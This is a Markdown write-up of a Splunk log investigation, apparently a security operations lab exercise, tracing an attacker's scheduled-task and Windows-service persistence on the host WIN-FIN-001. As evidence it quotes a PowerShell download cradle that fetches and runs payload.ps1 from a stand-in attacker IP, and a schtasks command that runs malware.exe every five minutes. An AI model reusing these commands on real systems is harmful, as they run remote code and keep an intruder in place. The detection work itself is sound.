# 04 - Persistence Mechanisms & Payload Execution

## 1. Objective
The objective of this investigation is to detect attacker persistence techniques and malicious payload execution on `WIN-FIN-001` by analyzing Scheduled Task creation (`Event ID 4688`), PowerShell download cradles (`Event ID 4688`), and unauthorized Windows Service installations (`Event ID 7045`) in Splunk.

---

## 2. Event ID 4688 - Scheduled Task Persistence (`schtasks.exe`)
**Description:** Event ID `4688` captures command-line executions of `schtasks.exe`, which attackers commonly abuse to ensure malware runs automatically at regular intervals.

### SPL Query
```spl
source="windows_security_logs.csv" event_id="4688" process_name=schtasks.exe 
| table _time, workstation, user, command_line, description
```

### Investigation Findings
* **Timestamp:** `2024-03-15 03:20:00.468 AM`
* **User & Host:** `rthompson` on `WIN-FIN-001`
* **Command Line:** `/create /tn "Updater" /tr "C:\malware.exe" /sc minute /mo 5`
* **Impact:** Created a disguised scheduled task named `"Updater"` configured to execute `C:\malware.exe` every **5 minutes**, establishing recurring persistence on the system.

---

## 3. Event ID 4688 - Malicious PowerShell Execution (`powershell.exe`)
**Description:** Monitoring `powershell.exe` spawned by `cmd.exe` helps detect fileless payload downloads and remote script execution.

### SPL Query
```spl
source="windows_security_logs.csv" event_id="4688" user=rthompson parent_process="cmd.exe" process_name=powershell.exe 
| table _time, workstation, user, process_name, command_line, description
```

### Investigation Findings
* **Timestamp:** `2024-03-15 03:25:00.468 AM`
* **User & Host:** `rthompson` on `WIN-FIN-001`
* **Process Chain:** `cmd.exe` -> `powershell.exe`
* **Command Line:** `IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/payload.ps1')`
* **Impact:** Used `Invoke-Expression (IEX)` with `Net.WebClient` to fetch and execute a remote PowerShell script (`payload.ps1`) directly in memory from the attacker's IP (`203.0.113.50`), matching the same external IP observed during the initial brute-force attack.

---

## 4. Event ID 7045 - Malicious Windows Service Installed
**Description:** Event ID `7045` is generated whenever a new service is installed on a Windows host, a common technique for system-level persistence.

### SPL Query
```spl
source="windows_security_logs.csv" event_id="7045" 
| table _time, workstation, user, service_name, service_binary, description
```

### Investigation Findings
* **Timestamp:** `2024-03-15 03:25:00.704 AM`
* **User & Host:** `rthompson` on `WIN-FIN-001`
* **Service Name:** `WindowsUpdater`
* **Service Binary Path:** `C:\Windows\Temp\malware.exe`
* **Baseline Comparison:** Unlike legitimate administrative service installations by `da_hrobinson` (`Print Spooler`, `Windows Defender`, `Splunk Universal Forwarder`), `WindowsUpdater` was installed by the compromised `rthompson` account pointing to a suspicious executable inside `C:\Windows\Temp\`.

---

## 5. Key Observation
* Between `03:20:00 AM` and `03:25:00 AM`, the attacker established **dual persistence** on `WIN-FIN-001` using both a scheduled task (`Updater`) and a background Windows service (`WindowsUpdater`), masquerading both as legitimate system update components.
* The PowerShell download cradle connected back to `203.0.113.50`—confirming the same Command & Control (C2) infrastructure used in Phase 1.

---

## 6. Conclusion & Next Steps
* Persistence and remote payload execution were confirmed on `WIN-FIN-001` under the compromised `rthompson` account.
* **Next Investigation Step:** Analyze subsequent `Event ID 4688` logs for external tool transfers (`certutil.exe`) and lateral movement activity (`psexec.exe`).

---

## 7. Evidence
![Scheduled Task Creation](../screenshots/12-Event-ID-4688-Schtasks-Persistence.png)
![PowerShell Download Cradle](../screenshots/13-Event-ID-4688-PowerShell-Payload.png)
![Malicious Service Installed](../screenshots/14-Event-ID-7045-Malicious-Service.png)
